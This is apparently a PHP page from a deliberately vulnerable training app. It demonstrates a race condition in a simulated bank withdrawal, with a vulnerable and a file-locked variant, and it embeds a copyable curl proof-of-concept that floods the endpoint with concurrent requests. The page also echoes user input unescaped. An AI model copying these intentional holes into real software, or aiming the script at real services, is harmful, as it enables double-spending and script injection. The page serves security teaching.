<?php
// DVPS - Race Condition Lab
session_start();
$vuln = $_GET['vuln'] ?? 'basic';

// Simulated bank account
if (!isset($_SESSION['balance'])) {
    $_SESSION['balance'] = 1000;
}

$message = '';

if ($_POST) {
    $amount = $_POST['amount'];

    switch($vuln) {
        case 'basic':
            // Vulnerable to race conditions
            $current_balance = $_SESSION['balance'];
            if ($current_balance >= $amount) {
                // Simulate processing delay
                usleep(100000); // 100ms delay
                $_SESSION['balance'] = $current_balance - $amount;
                $message = "Withdrawn $$amount. New balance: $" . $_SESSION['balance'];
            } else {
                $message = "Insufficient funds!";
            }
            break;

        case 'lock':
            // With file locking (better)
            $lock = fopen('race.lock', 'w');
            if (flock($lock, LOCK_EX)) {
                $current_balance = $_SESSION['balance'];
                if ($current_balance >= $amount) {
                    usleep(100000);
                    $_SESSION['balance'] = $current_balance - $amount;
                    $message = "Withdrawn $$amount. New balance: $" . $_SESSION['balance'];
                } else {
                    $message = "Insufficient funds!";
                }
                flock($lock, LOCK_UN);
            }
            fclose($lock);
            break;
    }
}
?>
<!DOCTYPE html>
<html>
<head>
    <title>Race Condition Lab - DVPS</title>
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <link rel="stylesheet" href="../../style.css">

</head>
<body>
    <div class="container">
        <h1>⚡ Race Condition Lab</h1>
        <a href="../index.php">← Back to Server Security Labs</a>

        <div class="vuln-type">
            <h3>Vulnerability Type: <?= ucfirst($vuln) ?> Race Condition</h3>
            <p>Current Balance: <span class="balance">$<?= $_SESSION['balance'] ?></span></p>
            <p>Try these attacks:</p>
            <ul>
                <li><strong>Basic Race:</strong> Send multiple concurrent withdrawal requests</li>
                <li><strong>TOCTOU:</strong> Time-of-check-time-of-use attacks</li>
                <li><strong>Limit Bypass:</strong> Bypass rate limits with parallel requests</li>
            </ul>
        </div>

        <div>
            <a href="?vuln=basic">Vulnerable</a> |
            <a href="?vuln=lock">With Locking</a>
        </div>

        <form method="POST" id="withdrawForm">
            <input type="hidden" name="vuln" value="<?= $vuln ?>">
            Withdraw Amount: <input type="number" name="amount" value="100" min="1">
            <button type="submit">Withdraw</button>
        </form>

        <?php if ($message): ?>
            <div class="message"><?= $message ?></div>
        <?php endif; ?>

        <div class="vuln-type">
            <h4>Race Condition Attack Script:</h4>
            <textarea style="width: 100%; height: 200px;" id="racePoc">
// Run this script multiple times simultaneously
<?php
$url = "http://your-dvps-url/race.php?vuln=basic";
$data = "amount=100";

for ($i = 0; $i < 10; $i++) {
    $ch = curl_init();
    curl_setopt($ch, CURLOPT_URL, $url);
    curl_setopt($ch, CURLOPT_POST, true);
    curl_setopt($ch, CURLOPT_POSTFIELDS, $data);
    curl_setopt($ch, CURLOPT_RETURNTRANSFER, true);
    $response = curl_exec($ch);
    echo "Request $i: $response\n";
    curl_close($ch);
}
?>
            </textarea>
            <button onclick="navigator.clipboard.writeText(document.getElementById('racePoc').value)">Copy POC</button>
        </div>
    </div>
</body>
</html>
